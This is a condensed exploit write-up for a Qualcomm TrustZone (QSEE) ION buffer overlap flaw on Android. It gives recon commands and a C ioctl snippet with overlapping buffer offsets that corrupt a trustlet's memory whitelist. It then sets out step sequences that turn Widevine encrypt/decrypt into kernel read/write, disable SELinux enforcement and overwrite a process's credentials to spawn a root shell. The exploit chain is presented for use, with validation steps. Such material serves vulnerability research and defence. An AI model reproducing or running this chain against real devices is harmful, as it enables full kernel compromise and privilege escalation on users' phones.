# TrustZone QSEE ION Buffer Overlap: Arbitrary Kernel Read/Write via TEE Whitelist Corruption

QSEE kernel module allows user-mode programs to share ION buffers w/ TrustZone trustlets by specifying offsets at which physical addresses are written into input buffer. No validation prevents two ION buffer addresses from being written to overlapping offsets. Overlapping `qsecom` heap buffer address w/ `system` heap scatter-gather entry corrupts whitelist → grants trustlet access to entire kernel physical memory. Widevine trustlet's symmetric encrypt/decrypt = memory copy primitive → arbitrary kernel read/write. Requires `/dev/qseecom` (not from `untrusted_app` SELinux context w/o separate escape).

## Indicators

1. No overlap validation in `QSEECOM_IOCTL_SEND_MODFD_CMD_64_REQ` — ioctl accepts up to 4 ION buffer FDs w/ offsets; no check for overlapping write offsets within input buffer
2. Whitelist size derived from user-controlled overlap — `qsecom` heap addr written over `len` field of `system` heap scatter-gather entry → arbitrarily large whitelisted region
3. Physical addresses not randomized — Android TrustZone operates on predictable physical addrs; `kallsyms` scannable from userspace via read primitive w/o hardcoded offsets
4. Widevine uses same symmetric key for encrypt+decrypt — `decrypt(encrypt(data)) == data` → reliable memory copy primitive once whitelist covers kernel physical memory

---

## Exploitation

### 1. Recon

```bash
ls -la /dev/qseecom
cat /proc/iomem | grep -i kernel
ls /vendor/lib64/mediadrm/ | grep widevine
```

### 2. Allocate ION Buffers

```
- 1x qsecom heap buffer (contiguous, 32-bit phys addr, after kernel in physical memory)
- 1x system heap buffer (0x2000 bytes → non-contiguous, produces 2 scatter-gather entries)
- Spray system heap buffers until one fits in 32 bits
  (test via QSEECOM_IOCTL_SEND_MODFD_CMD_REQ — 32-bit ioctl rejects >32-bit addrs)
```

### 3. Overlap Addresses to Corrupt Whitelist

Single `QSEECOM_IOCTL_SEND_MODFD_CMD_64_REQ` w/ 3 ION buffer slots:

```
Slot 1: system buffer at offset 0x100
        → writes scatter-gather array: [addr_lo (4B) | addr_hi (4B) | size (4B)]

Slot 2: qsecom buffer at offset 0x108
        → overwrites scatter-gather 'size' field w/ qsecom phys addr (large) → huge whitelisted size

Slot 3: same qsecom buffer at offset 0x9c
        → overwrites lower 4B of scatter-gather addr field w/ qsecom addr (32-bit → zeroes upper portion)

Result: whitelist entry base ≈ 0, size = qsecom_phys_addr → covers all kernel memory
```

```c
struct qseecom_send_modfd_cmd_req req = {0};
req.cmd_req_buf = input_buf; req.cmd_req_len = 0x200;
req.resp_buf = resp_buf;     req.resp_len = 0x200;

req.ifd_data[0].fd = system_heap_fd;  req.ifd_data[0].cmd_buf_offset = 0x100;
req.ifd_data[1].fd = qsecom_heap_fd;  req.ifd_data[1].cmd_buf_offset = 0x108;
req.ifd_data[2].fd = qsecom_heap_fd;  req.ifd_data[2].cmd_buf_offset = 0x9c;

ioctl(qseecom_fd, QSEECOM_IOCTL_SEND_MODFD_CMD_64_REQ, &req);
// whitelist entry covers phys addr 0 through kernel memory
```

### 4. Kernel Read via Widevine Encrypt/Decrypt

```
1. Map normal ION buffer for output
2. Widevine encrypt: source = target kernel phys addr, dest = normal ION buffer
3. Widevine decrypt: in-place on normal ION buffer
4. Map output ION buffer → userspace → read bytes
Note: AES-block-aligned (16B); read extra bytes, discard padding
```

### 5. Kernel Write via Widevine Encrypt/Decrypt

```
1. Write payload into normal ION buffer mapped in userspace
2. Widevine encrypt: in-place on normal ION buffer
3. Widevine decrypt: source = normal ION buffer, dest = target kernel phys addr
Note: pad payload to 16B boundary before encrypting
```

### 6. Resolve Kernel Symbols via kallsyms Scanning

```
1. Use read primitive to scan phys memory for kallsyms table
   (look for ASCII symbol names + addr arrays from kallsyms_lookup_name)
2. Parse to resolve symbol addrs (selinux_enforcing, cred struct offsets)
3. Use write primitive to overwrite targets — no hardcoded offsets, exploit is device/version-agnostic
```

---

## Validation

**CONFIRM:** After overlapping ioctl, use Widevine read sequence on known kernel phys addr (start of `.text`). Verify bytes match kernel binary (ELF/ARM64 header magic).

**EXPLOIT:** Scan kallsyms → locate `selinux_enforcing` → write zero via Widevine decrypt. Verify w/ `getenforce`.

**POC:** Spawn root shell via write primitive → overwrite `uid` in calling process's `cred` struct (resolved via kallsyms scan of `current_task` + cred offset).

---

## Key Takeaways

- ION buffer sharing must validate offsets don't overlap — w/o check, attacker constructs whitelist covering arbitrary physical memory
- Symmetric-key TEE ops = memory copy primitives — `decrypt(encrypt(data)) == data`; any trustlet w/ encrypt+decrypt over same key = kernel r/w gadget after whitelist bypass
- Physical memory not randomized on Android — kallsyms scanning reliable + offset-free
- ION buffer spray for 32-bit system heap pages only non-deterministic step — all others deterministic once `/dev/qseecom` accessible
- AES-block alignment (16B) required — reads: grab extra bytes + discard; writes: pad to 16B boundary before encrypt
